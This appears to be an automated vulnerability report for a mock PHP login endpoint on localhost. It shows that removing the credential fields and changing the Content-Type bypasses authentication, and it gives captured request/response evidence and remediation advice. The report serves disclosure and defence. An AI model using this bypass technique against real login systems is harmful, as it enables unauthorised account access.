# Authentication Logic Flaw: missing_field_loose_comparison on POST /php/login

Report IM-AUTH-07731F93 · Technical Report · Infinite Monkey

**Severity:** Medium · **Status:** Confirmed

| Field | Value |
|---|---|
| Severity | Medium |
| CVSS 3.1 | 6.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N) |
| CWE | CWE-697 Incorrect Comparison |
| Status | Confirmed. Confirm Execution returned confirmed = true. |
| Affected asset | http://127.0.0.1:9010 |
| Endpoint | POST /php/login |
| Vulnerable parameter | body.username, body.password, Content-Type |
| Vulnerability class | Authentication Logic Flaw |

## Summary

The mock login mutation returned an authenticated success state.

## Steps to reproduce

1. Send the original request: POST http://127.0.0.1:9010/php/login. Response status 401.
2. Change the request: removed body.username (Removed request field username.)
3. Change the request: removed body.password (Removed request field password.)
4. Change the request: changed Content-Type (The request parser changed selection.)
5. Send the changed request: POST http://127.0.0.1:9010/php/login. Response status 200.
6. Observed signals: status=success, access_token=[redacted]
7. Confirm Execution replayed the changed request independently: the bypass reproduced.

> These are the exchanges the backend recorded for the selected scenario.

## Request/response evidence

**Captured request** (full capture from Burp)

```text
POST /php/login HTTP/1.1
Host: 127.0.0.1:9010
Content-Type: application/json

{"username":"demo-user","password":"[redacted]"}
```

**Captured response** (full capture from Burp)

```text
HTTP/1.1 401 Unauthorized
Content-Type: application/json

{"status":"error","message":"Invalid credentials"}
```

**Original request** (recorded by the backend during the test, not a raw capture; relevant headers only)

```text
POST http://127.0.0.1:9010/php/login
Host: 127.0.0.1:9010
Content-Type: application/json
Cookie: im_php_session=[redacted]

{"username":"demo-user","password":"[redacted]"}
```

**Original response** (recorded by the backend during the test, not a raw capture; relevant headers only)

```text
Status: 401
Content-Type: application/json
Content-Length: 50

{"status":"error","message":"Invalid credentials"}
```

**Changed request** (recorded by the backend during the test, not a raw capture; relevant headers only)

```text
POST http://127.0.0.1:9010/php/login
Host: 127.0.0.1:9010
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
Cookie: im_php_session=[redacted]

```

**Changed response** (recorded by the backend during the test, not a raw capture; relevant headers only)

```text
Status: 200
Content-Type: application/json
Content-Length: 70
Set-Cookie: im_php_session=[redacted]; Path=/php

{"status":"success","access_token":"[redacted]"}
```

## Impact

Omitted or type-confused credentials can satisfy an authentication check, so an unauthenticated caller may receive a session or access token. The exact impact depends on the privileges attached to the resulting identity.

> General guidance for this vulnerability class, not an assessment of this target. Replace it with the impact you verified.

## Remediation

Validate presence and type at the HTTP boundary before authorization, reject collection shapes for scalar fields, and fail closed when a required guard is missing. Use one canonical parsed representation for both validation and business logic. Require an explicit credential field, reject null/empty values according to the credential policy, and use a type-safe credential comparison.

> General guidance for this vulnerability class.

## Analysis methodology

Retrieval-assisted review of the captured transaction, then a bounded set of scenario variants selected from the plan and sent to the target.

## Verification method

Confirm Execution replayed the winning request independently of the run.

## Confidence and evidence strength

| Field | Value |
|---|---|
| Evidence strength | Confirmed by a recorded verification step. |

## AI/RAG contribution

Model hypothesis: Missing credentials may reach a loose comparison. Model decision: The parser and comparison notes match the observed login shape.

## Knowledge references

- LOGIC-PARSER-001 (parser_content_type), retrieval score 0.91, cited by the model, source: https://medium.com/@21bec131/how-i-bypassed-a-billion-dollar-fintechs-mfa-with-a-single-content-type-twist-64642a09144d
- LOGIC-COMPARE-001 (missing_field_loose_comparison), retrieval score 0.89, cited by the model, source: https://www.php.net/manual/en/types.comparisons.php

## Limitations

- Missing information: Production comparison implementation.

## References

- [CWE-287: Improper Authentication](https://cwe.mitre.org/data/definitions/287.html)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [OWASP Top 10 A07:2021 Identification and Authentication Failures](https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/)
- [CWE-697](https://cwe.mitre.org/data/definitions/697.html)

> Cookies, authorization headers, tokens, password-like fields and e-mail local parts are masked as [redacted] in this export. The captured data itself is unchanged.
